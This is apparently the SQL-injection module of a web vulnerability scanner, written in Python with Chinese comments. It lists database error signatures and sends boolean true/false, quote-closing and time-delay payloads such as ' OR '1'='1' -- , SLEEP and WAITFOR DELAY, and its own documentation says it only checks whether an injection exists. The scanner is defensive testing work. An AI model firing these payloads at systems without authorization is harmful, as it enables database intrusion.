"""SQL 注入检测：错误线索 → 多上下文布尔差异 → 复测 → 分级。

只做存在性验证（读取类），不提取业务数据、不写数据库。

判定标准：
- 单次 500 / 响应变短 / 数据库错误文字 仅作为线索
- 高置信需要：基线稳定 + 真假条件引发可解释且可重复的业务差异 + 另一组条件一致
- 必须处理测试输入自身的回显，避免把“输入文字不同”误判为“查询行为不同”

相较初版的改进：
1. 数字参数不再只试数字型 payload；一组失败会继续尝试字符串型/引号型，
   覆盖 `WHERE id='{id}'` 这类把数字当字符串拼的场景。
2. 真假条件支持“方向反转”（`OR 1=1` 为真时返回全表、为假时回到基线），
   两个方向都能确认，反转方向给中等置信度。
3. 注释符覆盖 `-- ` 与 `#`，过滤场景下仍有机会探测。
4. 错误特征库补齐国产与 JVM/.NET 驱动报错，并一次性收集全部新增特征。
5. 排序/分页类参数额外做表达式型错误探测，产出“疑似排序参数注入”线索。
6. 可选时间盲注（`limits.sqli_time_based=true`），用于真假响应完全一致的页面。
"""
from __future__ import annotations

import random
import re
import string
import time
from typing import Any, Dict, List, Optional, Tuple

from ..baseline import (
    BaselineSample,
    business_rows,
    normalize_text,
    text_similarity,
)
from ..models import (
    Confidence,
    EvidenceRecord,
    FindingRecord,
    FindingStatus,
    ModuleStatus,
    ParamLocation,
    PluginResult,
    ScanContext,
    Severity,
    new_id,
)
from ..mutate import build_overrides, strip_echo
from .base import Plugin, register

# ---------------------------------------------------------------- 错误特征
ERROR_SIGNATURES: Dict[str, List[str]] = {
    "mysql": [
        "you have an error in your sql syntax",
        "warning: mysql_",
        "mysql_fetch_",
        "mysqli_fetch_",
        "sqlstate[hy000]",
        "sqlstate[42000]",
        "check the manual that corresponds to your",
        "supplied argument is not a valid mysql",
        "unclosed quotation mark",
        "com.mysql.jdbc",
        "mysqlnd",
        "mariadb",
    ],
    "postgresql": [
        "pg_query()",
        "pg_exec()",
        "unterminated quoted string at or near",
        "syntax error at or near",
        "current transaction is aborted",
        "org.postgresql",
        "psql:",
        "npgsql",
    ],
    "mssql": [
        "microsoft odbc sql server driver",
        "microsoft ole db provider for sql server",
        "incorrect syntax near",
        "microsoft sql native client",
        "conversion failed when converting",
        "sqlserver.jdbc",
    ],
    "sqlite": [
        "sqlite3::",
        "sqlite error",
        "sqliteexception",
        "unrecognized token:",
        '": syntax error',
        '": no such',
        "no such column:",
        "no such table:",
    ],
    "oracle": [
        "ora-00933",
        "ora-00921",
        "ora-01756",
        "ora-00911",
        "ora-00904",
        "quoted string not properly terminated",
        "ojdbc",
    ],
    "db2": ["db2 sql error", "sqlcode", "cli driver"],
    "domestic": [
        # 达梦 DM
        "第1行附近出现错误",
        "附近出现错误",
        "无效的列名",
        "无效的表或视图名",
        "语法分析出错",
        # 人大金仓 KingbaseES / 高斯 GaussDB / openGauss
        "错误: 语法错误",
        "错误: 在",
        "列不存在",
        "关系不存在",
        # OceanBase / TiDB
        "oceanbase",
        "tidb",
        "error 1105",
        "error 1064",
    ],
    "generic": [
        "sql syntax",
        "sql error",
        "database error",
        "pdoexception",
        "sequelize",
        "unhandledpromiserejection",
        "java.sql.sqlexception",
        "system.data.sqlclient",
    ],
}

# 过宽、容易出现在正常页面里的特征，不单独作为证据
GENERIC_IGNORE = {"near \""}

# 参数名暗示“排序/分页”，这类参数往往直接拼进 ORDER BY / LIMIT
SORT_PARAM_RE = re.compile(r"(sort|order|orderby|order_by|scol|sortfield|sort_field)", re.IGNORECASE)
PAGE_PARAM_RE = re.compile(r"(limit|offset|pagesize|page_size|size|pageno|page_no)", re.IGNORECASE)


def match_error_signatures(text: str) -> List[Tuple[str, str]]:
    lower = (text or "").lower()
    hits: List[Tuple[str, str]] = []
    for engine, sigs in ERROR_SIGNATURES.items():
        for sig in sigs:
            if sig in GENERIC_IGNORE:
                continue
            if sig in lower:
                hits.append((engine, sig))
    return hits


def new_errors(baseline_text: str, probe_text: str) -> List[Tuple[str, str]]:
    """只返回探测响应中新出现的错误特征（原页已有错误不算新增证据）。"""
    base = {sig for _, sig in match_error_signatures(baseline_text)}
    return [(engine, sig) for engine, sig in match_error_signatures(probe_text) if sig not in base]


def _rand_token(n: int = 6) -> str:
    return "".join(random.choices(string.ascii_lowercase, k=n))


QUOTE_PROBES = ["'", '"', "'\"", "')", "'))", "\\'"]


def _numeric_like(value: str) -> bool:
    v = (value or "").strip()
    if not v:
        return True
    if not re.fullmatch(r"-?\d+(\.\d+)?", v):
        return False
    try:
        return 0 <= int(float(v)) <= 99999
    except ValueError:
        return False


# ---------------------------------------------------------------- 布尔候选
def _styles(value: str) -> List[Dict[str, Any]]:
    """按“最可能命中”的顺序给出候选注入风格。

    每个风格包含两组真假条件；插件会依次尝试，成功即停止。
    """
    styles: List[Dict[str, Any]] = []
    numeric = _numeric_like(value)

    if numeric:
        styles.append({
            "style": "numeric_suffix",
            "pairs": [
                {"true": " AND 1=1", "false": " AND 1=2"},
                {"true": " AND 3>2", "false": " AND 3<2"},
            ],
        })
        styles.append({
            "style": "numeric_or",
            "pairs": [
                {"true": " OR 1=1", "false": " OR 1=2"},
                {"true": " OR 2>1", "false": " OR 3<2"},
            ],
        })

    for comment in ("-- ", "#"):
        styles.append({
            "style": f"string_and[{comment.strip()}]",
            "pairs": [
                {"true": f"' AND '1'='1' {comment}", "false": f"' AND '1'='2' {comment}"},
                {"true": f"' AND 'aa' LIKE 'a%' {comment}", "false": f"' AND 'aa' LIKE 'b%' {comment}"},
            ],
        })

    styles.append({
        "style": "string_or[-- ]",
        "pairs": [
            {"true": "' OR '1'='1' -- ", "false": "' OR '1'='2' -- "},
            {"true": "' OR 'aa' LIKE 'a%' -- ", "false": "' OR 'aa' LIKE 'b%' -- "},
        ],
    })

    if not numeric:
        # 有些页面把数字当字符串拼，数字型 payload 不会命中的情况下再补一次
        styles.append({
            "style": "quoted_numeric",
            "pairs": [
                {"true": "' AND 1=1 -- ", "false": "' AND 1=2 -- "},
                {"true": "' AND 2>1 -- ", "false": "' AND 1>2 -- "},
            ],
        })

    return styles


@register
class SQLiPlugin(Plugin):
    name = "sqli"
    version = "0.2"
    title = "SQL 注入"
    supported_locations = (ParamLocation.QUERY, ParamLocation.FORM, ParamLocation.JSON)

    def run(self, ctx: ScanContext) -> PluginResult:
        result = PluginResult(module=self.name, status=ModuleStatus.COMPLETED,
                              points_total=1, points_done=1)
        template = ctx.request_template
        param = ctx.parameter
        baseline: BaselineSample = ctx.baseline
        client = ctx.session
        prefix = ctx.probe_prefix or param.name

        if not baseline.ok:
            result.status = ModuleStatus.FAILED
            result.points_done = 0
            result.error = f"baseline unavailable (status={baseline.statuses})"
            return result

        baseline_issue = "" if baseline.stable else "baseline unstable; boolean diff disabled"
        if not baseline_issue and baseline.statuses and min(baseline.statuses) >= 500:
            baseline_issue = f"baseline HTTP {baseline.statuses[0]}; boolean diff disabled"

        evidence: List[EvidenceRecord] = []
        findings: List[FindingRecord] = []
        baseline_resp = baseline.representative
        context_hint = self._context_hint(param.name)

        # ---- 1. 错误线索（一次收集全部新增特征） -------------------------
        error_hits: List[Dict[str, Any]] = []
        seen_signatures: set = set()
        probes = list(QUOTE_PROBES)
        if context_hint in ("sort", "paging"):
            probes += [f"{param.original_value} ,1", f"{param.original_value},1"]

        for quote in probes:
            if ctx.cancelled() or client.remaining_budget() < 6:
                break
            payload = f"{param.original_value}{quote}" if quote in QUOTE_PROBES \
                else quote
            overrides = build_overrides(template, param, payload)
            resp = client.replay(template, overrides=overrides)
            result.requests_made += 1
            if resp.error:
                continue
            hits = new_errors(baseline_resp.text if baseline_resp else "", resp.text)
            if not hits:
                continue
            engine, sig = hits[0]
            if sig in seen_signatures:
                continue
            seen_signatures.add(sig)
            error_hits.append({"payload": payload, "engine": engine, "signature": sig,
                               "status": resp.status_code, "context": context_hint})
            evidence.append(
                EvidenceRecord(
                    probe_id=f"sqli-err-{prefix}-{new_id()[:8]}",
                    kind="http",
                    label=f"错误线索（{engine}）：{sig}",
                    request_summary=client.summarize(template, overrides),
                    response_snippet=resp.snippet(limit=1200, anchor=sig),
                    diff_summary=f"新增数据库错误特征（{engine}）：{sig}",
                    extra={"engine": engine, "signature": sig, "status": resp.status_code,
                           "context": context_hint},
                )
            )

        # ---- 2. 布尔差异：按风格依次尝试，成功即停 -----------------------
        confirmed = False
        detection = ""
        confidence = Confidence.HIGH
        detail: Dict[str, Any] = {"error_leads": error_hits, "context_hint": context_hint,
                                  "baseline": baseline.summary(), "styles_tried": []}
        seed_note = "（原值为空，已用页面内容作为种子）" if getattr(param, "seeded", False) else ""

        if not baseline_issue and client.remaining_budget() >= 12:
            max_styles = int(ctx.limits.get("sqli_max_styles", 3))
            for style in _styles(param.original_value)[:max_styles]:
                if ctx.cancelled() or client.remaining_budget() < 10:
                    break
                ok, orient, pairs = self._boolean_verify(
                    ctx, template, param, baseline, style, evidence, result
                )
                detail["styles_tried"].append({"style": style["style"], "confirmed": ok,
                                               "orientation": orient})
                if ok:
                    confirmed = True
                    detection = "boolean"
                    detail.update({"style": style["style"], "orientation": orient,
                                   "pairs": pairs, "retest": True, "seed_note": seed_note})
                    if orient in ("false_matches", "or_expansion"):
                        # 反转方向 / 结果集扩张属于强信号但不如“真条件回到基线”直观，
                        # 统一给中等置信度，避免在报告里夸大。
                        confidence = Confidence.MEDIUM
                    break
                if pairs:
                    detail.setdefault("pairs", pairs)

        # ---- 3. 可选时间盲注 ---------------------------------------------
        time_hit: Optional[Dict[str, Any]] = None
        if (not confirmed and not baseline_issue
                and bool(ctx.limits.get("sqli_time_based"))
                and client.remaining_budget() >= 12):
            time_hit = self._time_based(ctx, template, param, baseline, evidence, result)
            if time_hit:
                confirmed = True
                detection = "time"
                confidence = Confidence.HIGH
                detail["time_based"] = time_hit

        # ---- 4. 产出 ------------------------------------------------------
        if confirmed:
            is_time = detection == "time"
            findings.append(FindingRecord(
                rule_id="sqli.time_based" if is_time else "sqli.boolean_diff",
                category="sqli",
                title=("SQL 注入（时间盲注，已复测）" if is_time
                       else "SQL 注入（布尔条件差异，复测一致）"),
                url=template.url,
                method=template.method,
                parameter_location=param.location,
                parameter_name=param.name,
                severity=Severity.HIGH,
                confidence=confidence,
                status=FindingStatus.CONFIRMED,
                remediation=_REMEDIATION_SQLI,
                detail={**detail, "detection": detection or "boolean"},
                evidence=evidence,
            ))
        elif error_hits:
            findings.append(FindingRecord(
                rule_id="sqli.error_lead",
                category="sqli",
                title=self._lead_title(context_hint),
                url=template.url,
                method=template.method,
                parameter_location=param.location,
                parameter_name=param.name,
                severity=Severity.MEDIUM,
                confidence=Confidence.LOW,
                status=FindingStatus.LEAD,
                remediation=_REMEDIATION_SQLI,
                detail={**detail, "detection": "error_only",
                        "note": "仅观察到新增数据库错误线索，未取得稳定的布尔差异复测证据"},
                evidence=evidence,
            ))
            result.status = ModuleStatus.PARTIAL
        elif baseline_issue:
            result.status = ModuleStatus.PARTIAL
            result.unsupported_reason = baseline_issue
        elif detail.get("pairs"):
            result.status = ModuleStatus.COMPLETED

        # 基线拿到 0 条结果时，布尔判定不可靠，要明确说明而不是当成“无漏洞”
        if not confirmed and not error_hits:
            base_rows = business_rows(baseline.representative_text)
            if base_rows == 0:
                result.status = ModuleStatus.PARTIAL
                result.unsupported_reason = (
                    "基线业务结果为空，无法用真假条件证明差异；建议为搜索参数提供有效种子值"
                )
                detail["unsupported_reason"] = result.unsupported_reason

        result.findings = findings
        ctx.evidence_store.extend(evidence)
        return result

    # ------------------------------------------------------------------
    @staticmethod
    def _context_hint(name: str) -> str:
        if SORT_PARAM_RE.search(name or ""):
            return "sort"
        if PAGE_PARAM_RE.search(name or ""):
            return "paging"
        return "expression"

    @staticmethod
    def _lead_title(hint: str) -> str:
        if hint == "sort":
            return "疑似排序参数注入（触发数据库错误，未确认）"
        if hint == "paging":
            return "疑似分页参数注入（触发数据库错误，未确认）"
        return "SQL 注入线索（触发数据库语法错误，未确认）"

    @staticmethod
    def _sim_to_base(resp, payload: str, base_norm: str, base_status: int,
                     mask=None) -> float:
        """探测响应（去掉自身回显后）与基线的相似度。

        不能把基线里的原始值也替换掉：原始值往往同时出现在结果行里
        （例如搜索 laptop 会返回名为 laptop 的记录），替换会污染结果内容。
        mask：基线的动态噪声掩码，用于把时间戳/随机内容从两侧同时抹掉。
        """
        if resp.status_code != base_status:
            return 0.0
        if not base_norm:
            return 1.0
        norm = normalize_text(strip_echo(resp.text, payload, "<INJ>"))
        if mask is not None:
            norm = mask(norm)
        # 长页面改用 Jaccard 近似，避免全文 SequenceMatcher 的二次复杂度
        if len(base_norm) + len(norm) > 20000:
            from ..baseline import shingle_similarity
            return shingle_similarity(base_norm, norm)
        return text_similarity(base_norm, norm)

    def _boolean_verify(self, ctx: ScanContext, template, param, baseline: BaselineSample,
                        style: Dict[str, Any], evidence: List[EvidenceRecord],
                        result: PluginResult) -> Tuple[bool, str, List[Dict[str, Any]]]:
        client = ctx.session
        baseline_resp = baseline.representative
        base_text = baseline_resp.text if baseline_resp else ""
        base_norm = baseline.masked_text or normalize_text(base_text)
        base_status = baseline_resp.status_code if baseline_resp else 200
        base_rows = business_rows(base_text)
        prefix = ctx.probe_prefix or param.name
        style_name = style["style"]

        pair_records: List[Dict[str, Any]] = []
        orientations: List[str] = []
        confirmed_pairs = 0

        for idx, pair in enumerate(style["pairs"], start=1):
            if ctx.cancelled() or client.remaining_budget() < 8:
                break
            payload_true = f"{param.original_value}{pair['true']}"
            payload_false = f"{param.original_value}{pair['false']}"
            seq = [("true", payload_true), ("false", payload_false)] * 2

            true_resps, false_resps = [], []
            for kind, payload in seq:
                if ctx.cancelled() or client.remaining_budget() < 2:
                    break
                overrides = build_overrides(template, param, payload)
                resp = client.replay(template, overrides=overrides)
                result.requests_made += 1
                if resp.error:
                    continue
                (true_resps if kind == "true" else false_resps).append((payload, resp))

            if len(true_resps) < 2 or len(false_resps) < 2:
                pair_records.append({"pair": idx, "result": "incomplete"})
                continue

            def _norm(payload: str, resp) -> str:
                return normalize_text(strip_echo(resp.text, payload, "<INJ>"))

            t_norm = [_norm(p, r) for p, r in true_resps]
            f_norm = [_norm(p, r) for p, r in false_resps]
            t_consistent = max(text_similarity(t_norm[0], x) for x in t_norm[1:]) >= 0.995
            f_consistent = max(text_similarity(f_norm[0], x) for x in f_norm[1:]) >= 0.995

            sim_tf = text_similarity(t_norm[0], f_norm[0])
            t_rows = [business_rows(r.text) for _, r in true_resps]
            f_rows = [business_rows(r.text) for _, r in false_resps]
            t_status = [r.status_code for _, r in true_resps]
            f_status = [r.status_code for _, r in false_resps]

            discriminates = (sim_tf <= 0.98) or (t_rows[0] != f_rows[0]) or (t_status[0] != f_status[0])
            t_sims = [self._sim_to_base(r, p, base_norm, base_status, baseline.mask)
                      for p, r in true_resps]
            f_sims = [self._sim_to_base(r, p, base_norm, base_status, baseline.mask)
                      for p, r in false_resps]

            # 方向判定：必须“一侧贴近基线、另一侧明显偏离”，
            # 且两侧至少拉开 0.08 的相似度差距，避免把轻微差异当成注入证据。
            # 阈值取 0.93：注入 payload 本身会把回显改长，真条件通常落在 0.94~0.99。
            t_low, f_high = min(t_sims), max(f_sims)
            f_low, t_high = min(f_sims), max(t_sims)
            orientation = ""
            if t_low >= 0.93 and t_low - f_high >= 0.08:
                orientation = "true_matches"
            elif f_low >= 0.93 and f_low - t_high >= 0.08:
                orientation = "false_matches"

            # OR 型场景：多列搜索里注释会截断后续条件，真假两侧都可能偏离基线。
            # 此时用“结果集扩张/收缩”作为证据：真条件结果多于基线、假条件不多于基线。
            if not orientation and "_or" in style_name and t_consistent and f_consistent:
                if t_rows[0] > max(base_rows, 0) and f_rows[0] <= max(base_rows, 0):
                    orientation = "or_expansion"

            pair_ok = bool(discriminates and orientation and t_consistent and f_consistent)
            if pair_ok:
                confirmed_pairs += 1
                orientations.append(orientation)

            diff_text = (f"{style_name} pair#{idx} rows(base,t,f)=({base_rows},{t_rows[0]},{f_rows[0]}) "
                         f"sim(t,f)={sim_tf:.3f} sim_base(t,f)=({t_sims[0]:.3f},{f_sims[0]:.3f}) "
                         f"orient={orientation or '-'} "
                         f"consistent(t={t_consistent},f={f_consistent})")
            evidence.append(EvidenceRecord(
                probe_id=f"sqli-bool-{prefix}-{new_idx()}-t",
                kind="http",
                label=f"真条件 payload（{style_name} 第 {idx} 组）",
                request_summary=client.summarize(template, build_overrides(template, param, payload_true)),
                response_snippet=true_resps[0][1].snippet(limit=800),
                diff_summary=diff_text,
                extra={"variant": "true", "payload": payload_true, "style": style_name,
                       "business_rows": t_rows[0], "orientation": orientation},
            ))
            evidence.append(EvidenceRecord(
                probe_id=f"sqli-bool-{prefix}-{new_idx()}-f",
                kind="http",
                label=f"假条件 payload（{style_name} 第 {idx} 组）",
                request_summary=client.summarize(template, build_overrides(template, param, payload_false)),
                response_snippet=false_resps[0][1].snippet(limit=800),
                diff_summary=diff_text,
                extra={"variant": "false", "payload": payload_false, "style": style_name,
                       "business_rows": f_rows[0], "orientation": orientation},
            ))
            pair_records.append({
                "pair": idx,
                "style": style_name,
                "payload_true": payload_true,
                "payload_false": payload_false,
                "business_rows": {"baseline": base_rows, "true": t_rows[0], "false": f_rows[0]},
                "sim_true_false": round(sim_tf, 4),
                "sim_base_true": round(t_sims[0], 4),
                "sim_base_false": round(f_sims[0], 4),
                "orientation": orientation,
                "true_consistent": t_consistent,
                "false_consistent": f_consistent,
                "status_true": t_status,
                "status_false": f_status,
                "result": "discriminated" if pair_ok else "no_diff",
                "diff_summary": diff_text,
            })

        consistent_orientation = orientations[0] if orientations and all(
            o == orientations[0] for o in orientations) else ""
        ok = confirmed_pairs >= 2 and bool(consistent_orientation)
        return ok, consistent_orientation, pair_records

    # ------------------------------------------------------------------
    def _time_based(self, ctx: ScanContext, template, param, baseline: BaselineSample,
                    evidence: List[EvidenceRecord], result: PluginResult) -> Optional[Dict[str, Any]]:
        """时间盲注：显式开启时执行，用 0 / 半延迟 / 全延迟三点做线性校验。

        覆盖数字上下文、字符串引号闭合、MSSQL WAITFOR；仅当延迟随参数线性增长、
        且两次复测一致时才确认，降低网络抖动导致的误判。
        """
        client = ctx.session
        delay = float(ctx.limits.get("sqli_time_delay", 3.0))
        full = int(delay)
        half = max(1, full // 2)
        variants = [
            ("mysql", f" AND SLEEP({full})", f" AND SLEEP({half})", " AND SLEEP(0)"),
            ("mysql-quoted", f"' AND SLEEP({full})-- ", f"' AND SLEEP({half})-- ",
             "' AND SLEEP(0)-- "),
            ("postgresql", f" AND pg_sleep({full})", f" AND pg_sleep({half})", " AND pg_sleep(0)"),
            ("mssql", f";WAITFOR DELAY '0:0:{full}'-- ", f";WAITFOR DELAY '0:0:{half}'-- ",
             ";WAITFOR DELAY '0:0:0'-- "),
        ]
        baseline_resp = baseline.representative
        base_status = baseline_resp.status_code if baseline_resp else 200

        for engine, slow, mid, fast in variants:
            samples: List[Dict[str, Any]] = []
            passed = True
            for repeat in range(2):
                if ctx.cancelled() or client.remaining_budget() < 8:
                    passed = False
                    break
                payloads = [f"{param.original_value}{slow}",
                            f"{param.original_value}{mid}",
                            f"{param.original_value}{fast}"]
                resps = []
                for payload in payloads:
                    resp = client.replay(template, overrides=build_overrides(template, param, payload))
                    result.requests_made += 1
                    if resp.error:
                        resp = None
                    resps.append(resp)
                if any(r is None for r in resps):
                    passed = False
                    break
                slow_ms, mid_ms, fast_ms = (r.elapsed_ms for r in resps)
                linear = (slow_ms >= delay * 1000 * 0.8
                          and mid_ms >= delay * 1000 * 0.35
                          and slow_ms - fast_ms >= delay * 1000 * 0.6
                          and slow_ms > mid_ms * 1.2)
                sample = {
                    "slow_ms": round(slow_ms, 1),
                    "mid_ms": round(mid_ms, 1),
                    "fast_ms": round(fast_ms, 1),
                    "delta_ms": round(slow_ms - fast_ms, 1),
                    "linear": linear,
                }
                samples.append(sample)
                evidence.append(EvidenceRecord(
                    probe_id=f"sqli-time-{param.name}-{new_idx()}",
                    kind="http",
                    label=f"时间盲注线性校验（{engine}）",
                    request_summary=client.summarize(template, build_overrides(template, param, payloads[0])),
                    response_snippet=(resps[0].text or "")[:300],
                    diff_summary=(f"slow={slow_ms:.0f}ms mid={mid_ms:.0f}ms fast={fast_ms:.0f}ms "
                                  f"linear={linear}"),
                    extra={"engine": engine, "payload": payloads[0],
                           "control": payloads[2], **sample},
                ))
                if not linear:
                    passed = False
                    break

            if passed and len(samples) == 2:
                payload = f"{param.original_value}{slow}"
                confirm = client.replay(template, overrides=build_overrides(template, param, payload))
                result.requests_made += 1
                if confirm.ok and confirm.status_code == base_status:
                    return {"engine": engine, "samples": samples, "delay_seconds": delay,
                            "payload": payload, "linear_check": True}
        return None


def new_idx() -> str:
    return new_id()[:8]


_REMEDIATION_SQLI = (
    "使用参数化查询/预编译语句（如 Python DB-API 的占位符、SQLAlchemy 绑定参数）；"
    "动态表名、列名、排序方向等结构元素使用允许列表（allowlist）校验；"
    "对输入做类型校验；数据库账号遵循最小权限；避免拼接字符串构建 SQL。"
)